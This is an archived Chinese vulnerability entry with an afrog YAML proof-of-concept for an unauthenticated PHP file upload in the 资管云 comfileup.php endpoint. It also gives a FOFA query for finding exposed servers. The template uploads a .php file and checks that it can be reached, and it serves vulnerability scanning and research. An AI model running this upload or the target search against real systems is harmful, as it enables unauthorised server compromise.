---
title: 'ziguanyun-comfileup-fileupload: 资管云comfileup.php前台文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 资管云comfileup
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ziguanyun-comfileup-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/H4e57wKyYlhRIjELaoJWoFnkXmEztr42zHOaeyPoYH-mi8h29KRwzHqF5gK2eKQlFw99YGVsDiT0hla8XM_CP0Sx5cp5EZgHNXiBtvx_ViQv0OSYJMutX5_3__J4
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E8%B5%84%E7%AE%A1%E4%BA%91/%E8%B5%84%E7%AE%A1%E4%BA%91comfileup.php%E5%89%8D%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(XVE-2024-18154).md
- http://www.wwlib.cn/index.php/artread/artid/10405.html
- https://www.ddpoc.com/DVB-2024-7673.html
- https://www.secevery.com/toBugInfo?id=1815999821702668289
- https://www.tutusec.com/664.html
---

# ziguanyun-comfileup-fileupload: 资管云comfileup.php前台文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H4e57wKyYlhRIjELaoJWoFnkXmEztr42zHOaeyPoYH-mi8h29KRwzHqF5gK2eKQlFw99YGVsDiT0hla8XM_CP0Sx5cp5EZgHNXiBtvx_ViQv0OSYJMutX5_3__J4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：资管云comfileup
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

百易云资产管理运营系统 comfileup.php 接口存在文件上传漏洞，未经身份验证的攻击者通过漏洞上传恶意后门文件，执行任意代码，从而获取到服务器权限。fofa：body="不要着急，点此" || title="资管云"

## PoC

```yaml
id: ziguanyun-comfileup-fileupload
info:
  name: 资管云comfileup.php前台文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    百易云资产管理运营系统 comfileup.php 接口存在文件上传漏洞，未经身份验证的攻击者通过漏洞上传恶意后门文件，执行任意代码，从而获取到服务器权限。
    fofa：body="不要着急，点此" || title="资管云"
  reference:
    - https://cn-sec.com/archives/3017622.html
  tags: ziguanyun,fileupload
  created: 2025/03/13

set:
  hostname: request.url.host
  randstr: randomLowercase(8)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /comfileup.php
      headers:
        Content-Type: multipart/form-data; boundary=--------{{rboundary}}
      body: |
        ----------{{rboundary}}
        Content-Disposition: form-data; name="file";filename="{{randstr}}.php"

        {{randstr}}
        ----------{{rboundary}}--
    expression: response.status == 200 &&  response.body.bcontains(b'"vpath":')
    output:
      search: '"\"vpath\":\"(?P<vpath>.*?)\"".bsubmatch(response.body)'
      vpath: replaceAll(search["vpath"], "\\", "")
  r1:
    request:
      method: GET
      path: /{{vpath}}
    expression: response.status == 200 && response.body.bcontains(bytes(randstr))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ziguanyun-comfileup-fileupload-资管云comfileup-php前台文件上传漏洞.yaml`](../../pocs/2025/2025_ziguanyun-comfileup-fileupload-资管云comfileup-php前台文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ziguanyun-comfileup-fileupload.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E8%B5%84%E7%AE%A1%E4%BA%91/%E8%B5%84%E7%AE%A1%E4%BA%91comfileup.php%E5%89%8D%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(XVE-2024-18154).md
- http://www.wwlib.cn/index.php/artread/artid/10405.html
- https://www.ddpoc.com/DVB-2024-7673.html
- https://www.secevery.com/toBugInfo?id=1815999821702668289
- https://www.tutusec.com/664.html
